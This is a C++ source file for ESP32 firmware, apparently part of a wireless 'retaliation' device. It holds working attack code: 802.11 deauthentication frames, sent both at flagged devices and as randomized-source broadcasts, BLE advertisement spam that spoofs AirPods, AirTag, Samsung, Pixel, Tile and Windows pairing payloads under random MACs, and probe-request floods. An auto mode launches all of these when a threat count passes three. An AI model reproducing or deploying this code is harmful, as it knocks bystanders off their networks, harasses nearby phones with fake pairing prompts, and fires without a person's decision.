#include "retaliation.h"
#include "hardware.h"

#include <WiFi.h>
#include <esp_wifi.h>
#include <BLEDevice.h>
#include <BLEAdvertising.h>
#include <BLEUtils.h>

RetaliationEngine retaliation;

extern "C" {
  esp_err_t esp_wifi_80211_tx(wifi_interface_t ifx, const void *buffer, int len, bool en_sys_seq);
}

// ── BLE Profiles ──
const BLEProfile BLE_PROFILES[] = {
  {"AirPods Pro",    0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x01, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"AirPods Max",    0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x0A, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"AirTag",         0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x01, 0x19, 0x07, 0x01, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00}, 31},
  {"Samsung Buds",   0x0075, {0x0B, 0xFF, 0x75, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Pixel Buds",     0x00E0, {0x0B, 0xFF, 0xE0, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Apple TV",       0x004C, {0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, 0x05, 0x20, 0x75, 0xaa, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12}, 17},
  {"Tile Tracker",   0x005D, {0x0B, 0xFF, 0x5D, 0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"SmartTag",       0x0075, {0x0B, 0xFF, 0x75, 0x00, 0x01, 0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x01}, 12},
  {"Xiaomi Mi",      0x0576, {0x0B, 0xFF, 0x76, 0x05, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08}, 12},
  {"Windows",        0x0006, {0x07, 0xFF, 0x06, 0x00, 0x03, 0x00, 0x00}, 7},
};

const int BLE_PROFILE_COUNT = sizeof(BLE_PROFILES) / sizeof(BLE_PROFILES[0]);

// ── 802.11 Deauth Frame ──
struct DeauthFrame {
  uint16_t frameCtrl;
  uint16_t duration;
  uint8_t  da[6];
  uint8_t  sa[6];
  uint8_t  bssid[6];
  uint16_t seqCtrl;
  uint16_t reasonCode;
} __attribute__((packed));

static DeauthFrame makeDeauthFrame(const uint8_t* bssid) {
  DeauthFrame f;
  f.frameCtrl = 0x00C0;  // type=mgmt, subtype=deauth
  f.duration = 0;
  memcpy(f.da, bssid, 6);
  memcpy(f.sa, bssid, 6);
  memcpy(f.bssid, bssid, 6);
  f.seqCtrl = 0;
  f.reasonCode = 1;
  return f;
}

void RetaliationEngine::begin() {
  _active = false;
  _mode = RETAL_IDLE;
  _packetsSent = 0;
  _autoRetaliate = false;
  _autoThreshold = ANOMALY_SCORE_TRIGGER;
}

void RetaliationEngine::task(void* param) {
  RetaliationEngine* eng = (RetaliationEngine*)param;
  TickType_t lastWake = xTaskGetTickCount();

  while (true) {
    if (eng->_active) {
      switch (eng->_mode) {
        case RETAL_DEAUTH:
        case RETAL_FULL:
          eng->sendDeauthFrames();
          break;
        case RETAL_BLE:
          eng->sendBLESpam();
          break;
        case RETAL_PROBE:
          eng->sendProbeFlood();
          break;
        default:
          break;
      }

      // Auto-stop after duration
      if (millis() - eng->_startTime > RETALIATION_DURATION_MS) {
        eng->_active = false;
        eng->_mode = RETAL_IDLE;
      }

      // Auto-retaliation check
      if (eng->_autoRetaliate && !eng->_active) {
        int threats = db.getThreatCount();
        if (threats > 3) {
          eng->triggerFull();
        }
      }
    }

    vTaskDelayUntil(&lastWake, pdMS_TO_TICKS(10));
  }
}

void RetaliationEngine::triggerFull() {
  if (_active) return;
  _mode = RETAL_FULL;
  _active = true;
  _startTime = millis();
  _packetsSent = 0;
  _deauthSent = 0;
  _bleSent = 0;
  _probeSent = 0;
  _chanIdx = 0;
  _bleProfileIdx = 0;
}

void RetaliationEngine::triggerDeauth() {
  if (_active) return;
  _mode = RETAL_DEAUTH;
  _active = true;
  _startTime = millis();
  _packetsSent = 0;
  _deauthSent = 0;
}

void RetaliationEngine::triggerBLE() {
  if (_active) return;
  _mode = RETAL_BLE;
  _active = true;
  _startTime = millis();
  _packetsSent = 0;
  _bleSent = 0;
}

void RetaliationEngine::triggerStop() {
  _active = false;
  _mode = RETAL_IDLE;
}

uint32_t RetaliationEngine::getTimeRemaining() const {
  if (!_active) return 0;
  uint32_t elapsed = millis() - _startTime;
  if (elapsed >= RETALIATION_DURATION_MS) return 0;
  return RETALIATION_DURATION_MS - elapsed;
}

void RetaliationEngine::sendDeauthFrames() {
  uint32_t now = millis();

  // Channel hop every 100ms
  if (now - _lastChannelChange > 100) {
    _chanIdx = (_chanIdx + 1) % 3;
    _currentChannel = _retChannels[_chanIdx];
    esp_wifi_set_channel(_currentChannel, WIFI_SECOND_CHAN_NONE);
    _lastChannelChange = now;
  }

  // Send broadcast deauth on current channel
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  uint8_t randomBssid[6];
  esp_fill_random(randomBssid, 6);

  // Target known threats specifically
  int totalDevices = db.deviceCount();
  int targetsSent = 0;

  for (int i = 0; i < totalDevices && targetsSent < 3; i++) {
    DeviceRecord* d = db.getDevice(i);
    if (!d) continue;
    if (d->flags & DEVICE_OWNER) continue;
    if (d->channel != _currentChannel && d->channel != 0) continue;

    float threat = db.computeThreatScore(i);
    if (threat < ANOMALY_SCORE_TRIGGER) continue;

    DeauthFrame frame = makeDeauthFrame(d->mac);
    esp_wifi_80211_tx(WIFI_IF_STA, &frame, sizeof(frame), false);
    _packetsSent++;
    _deauthSent++;
    targetsSent++;
  }

  // Also send broadcast deauth
  DeauthFrame bcast = makeDeauthFrame(broadcast);
  // Randomize source
  esp_fill_random(bcast.sa, 6);
  esp_fill_random(bcast.bssid, 6);
  esp_wifi_80211_tx(WIFI_IF_STA, &bcast, sizeof(bcast), false);
  _packetsSent++;
  _deauthSent++;
}

void RetaliationEngine::sendBLESpam() {
  uint32_t now = millis();

  if (now - _lastBLEProfileChange < 100) return;
  _lastBLEProfileChange = now;

  BLEDevice::stopAdvertising();
  BLEDevice::startAdvertising();

  BLEAdvertising* adv = BLEDevice::getAdvertising();
  adv->stop();

  const BLEProfile& profile = BLE_PROFILES[_bleProfileIdx % BLE_PROFILE_COUNT];
  _bleProfileIdx++;

  BLEAdvertisementData data;
  data.setManufacturerData(std::string((const char*)profile.data, profile.dataLen));

  // Generate random MAC for each profile
  uint8_t randomMac[6];
  esp_fill_random(randomMac, 6);
  randomMac[0] = (randomMac[0] & 0xFE) | 0x02; // Locally administered, unicast
  esp_base_mac_addr_set(randomMac);

  adv->setAdvertisementData(data);
  adv->setScanResponseData(data);
  adv->start();

  _packetsSent++;
  _bleSent++;
}

void RetaliationEngine::sendProbeFlood() {
  // Generate probe requests with random SSIDs
  uint8_t packet[128];
  memset(packet, 0, sizeof(packet));

  // Probe request frame header
  packet[0] = 0x40; // Type: Management, Subtype: Probe Request
  packet[1] = 0x00;
  packet[2] = 0x00; // Duration
  packet[3] = 0x00;

  // Destination: broadcast
  memset(&packet[4], 0xFF, 6);
  // Source: random MAC
  esp_fill_random(&packet[10], 6);
  packet[10] = (packet[10] & 0xFE) | 0x02;
  // BSSID: broadcast
  memset(&packet[16], 0xFF, 6);
  // Seq: auto-filled

  // SSID tag (random length 1-32)
  uint8_t ssidLen = rand() % 32 + 1;
  packet[24] = 0;  // Tag: SSID
  packet[25] = ssidLen;
  esp_fill_random(&packet[26], ssidLen);
  for (int j = 0; j < ssidLen; j++) {
    packet[26 + j] = 'a' + (packet[26 + j] % 26);
  }

  esp_wifi_80211_tx(WIFI_IF_STA, packet, 24 + 2 + ssidLen, false);
  _packetsSent++;
  _probeSent++;
}
